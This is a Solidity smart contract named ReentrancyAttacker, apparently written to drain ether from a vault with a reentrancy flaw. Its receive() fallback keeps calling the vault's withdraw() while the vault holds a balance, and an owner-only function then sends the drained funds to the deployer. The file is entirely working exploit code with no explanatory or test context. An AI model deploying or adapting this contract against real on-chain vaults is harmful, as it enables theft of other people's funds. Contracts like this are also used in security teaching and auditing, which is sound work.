// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.38;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttacker {
    address public immutable owner;
    IVault public immutable vault;
    uint256 public reentrantCalls;

    constructor(IVault vault_) {
        owner = msg.sender;
        vault = vault_;
    }

    function attack() external payable {
        require(msg.value > 0, "attack funding required");
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    function withdrawFunds() external {
        require(msg.sender == owner, "Not authorized");
        uint256 amount = address(this).balance;
        require(amount > 0, "No funds");

        (bool success,) = payable(owner).call{value: amount}("");
        require(success, "Transfer failed");
    }

    receive() external payable {
        if (address(vault).balance > 0) {
            reentrantCalls++;
            vault.withdraw();
        }
    }
}
